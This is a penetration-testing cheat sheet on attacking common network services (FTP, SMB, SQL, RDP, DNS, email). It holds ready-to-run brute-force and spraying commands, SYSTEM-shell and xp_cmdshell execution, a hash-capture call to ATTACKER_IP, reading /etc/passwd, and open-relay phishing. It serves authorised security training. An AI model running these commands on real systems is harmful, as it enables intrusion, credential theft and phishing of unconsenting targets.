---
tool: Attacking common services
slug: attacking-services
kind: technique
stages: [pre-compromise]
group: service-enum
order: 75
targets: [windows, linux]
category: FTP, SMB, SQL, RDP, DNS and email attacks
platforms: [network, linux, windows]
services: [ftp, smb, mssql, mysql, rdp, dns, smtp, imap, pop3]
ports: [21, 25, 53, 110, 143, 445, 1433, 3306, 3389]
tags: [ftp, smb, mssql, rdp, dns, smtp, brute-force, zone-transfer, xp_cmdshell, relay, o365, open-relay, mail]
attack: [T1110, T1210, T1021, T1046]
summary: Past enumeration: turning an open service into access. Anonymous and brute-forced logins, SQL command execution, RDP session hijack, DNS zone transfers, and SMTP user enumeration and relay. The attack side of the services you found on the port scan.
references:
  - HackTricks: pentesting methodology | https://hacktricks.wiki/en/generic-methodologies-and-resources/pentesting-methodology.html
  - The Hacker Recipes | https://www.thehacker.recipes/
---

## When to reach for it

After the port scan and service enumeration, when you have an open service and want access or execution, not just a banner. Enumeration (`service-enum`, `smb-enum`, `snmp-enum`) tells you what is there; this is what you do with it. Always try the unauthenticated angle first, then weak and default credentials, then the service-specific abuse.

## FTP (21)

Try anonymous first; `nmap -sC` runs `ftp-anon`, which flags the login and lists the root. In the client, `ls`/`cd` browse, `get`/`mget` download and `put`/`mput` upload. No anonymous access? Brute a real login (see [Login brute-forcing](/cpts/#tool-brute-forcing)):

```bash
ftp TARGET                                   # anonymous / <blank>  (ftp TARGET 2121 for a non-standard port)
nmap -p21 -sC -sV TARGET                     # ftp-anon: anonymous login + file list
medusa -u fiona -P rockyou.txt -h TARGET -M ftp   # or: hydra -l fiona -P rockyou.txt -f ftp://TARGET:2121
# writable root + a web root served from it = upload a webshell
```

**FTP bounce** — abuse a reachable FTP server's `PORT` command to scan a host you cannot reach directly, using the FTP box as a proxy:

```bash
nmap -Pn -v -n -b anonymous:password@FTP_PROXY -p80 INTERNAL_TARGET
```

## SMB (445)

Enumerate first (see the [SMB enumeration note](/cpts/#tool-smb-enum)); the attacks are spray, execute and relay:

```bash
netexec smb TARGET -u users.txt -p 'Welcome1' --continue-on-success   # spray
netexec smb TARGET -u user -p pass -x whoami                          # exec (Pwn3d!)
impacket-psexec 'DOMAIN/user:pass@TARGET'                             # SYSTEM shell
# coerce + relay unsigned SMB -> see responder / ntlm-relay notes
```

## SQL: MSSQL (1433) & MySQL (3306)

Fuller coverage is in the [database-attacks note](/cpts/#tool-database-attacks); the headline is command execution:

```bash
impacket-mssqlclient 'DOMAIN/user:pass@TARGET' -windows-auth
# in the SQL shell:
#   enable_xp_cmdshell;  xp_cmdshell 'whoami'
#   EXEC xp_dirtree '\\ATTACKER_IP\share';   -- capture the service NetNTLM hash
mysql -h TARGET -u root -p                   # then: SELECT load_file('/etc/passwd');
```

## RDP (3389)

Brute and hijack; Pass-the-Hash RDP is in the [RDP access note](/cpts/#tool-rdp-access):

```bash
hydra -L users.txt -p 'Welcome1' rdp://TARGET            # keep -t low
# session hijack as SYSTEM (no password), when another user has a disconnected session:
query user & tscon <ID> /dest:rdp-tcp#<n>
```

## DNS (53)

```bash
dig axfr @TARGET DOMAIN                       # zone transfer: the whole namespace
dnsenum --dnsserver TARGET DOMAIN
nsupdate                                      # dynamic updates: add a record if allowed
```

## Email (25/110/143/465/587/993/995)

Check the `MX` record first — it tells you whether mail is cloud (Outlook/Google) or a custom server, which decides the whole approach:

```bash
host -t MX DOMAIN                                    # outlook.com / google = cloud; else custom
nmap -p25,110,143,465,587,993,995 -sV -sC TARGET     # enumerate the mail ports + smtp-commands
smtp-user-enum -M RCPT -U users.txt -D DOMAIN -t TARGET   # valid-user oracle (VRFY/EXPN/RCPT)
nmap -p25 --script smtp-open-relay TARGET            # open relay? -> spoof/phish with swaks
swaks --from notifications@DOMAIN --to staff@DOMAIN --server TARGET --body "survey: http://..."
hydra -L users.txt -p 'Company01!' pop3://TARGET     # spray a found password (also smtp/imap)
```

Cloud mail (Microsoft 365) is enumerated and sprayed with service-aware tools, not Hydra — `o365spray` validates the tenant, enumerates users, then sprays with lockout safety; `MailSniper` does OWA/EWS:

```bash
o365spray --validate --domain DOMAIN
o365spray --enum -U users.txt --domain DOMAIN
o365spray --spray -U found.txt -p 'Autumn2026!' --count 1 --lockout 1 --domain DOMAIN
```

## Notes

Service attacks are loud and some are destructive (a relay authenticates as a real user; a brute can lock accounts; `xp_cmdshell` runs as the SQL service account). Stay inside scope, mind the lockout policy, and record which service and account yielded access. Captured hashes and credentials are sensitive loot to handle with the engagement data. In-scope, authorised testing only.
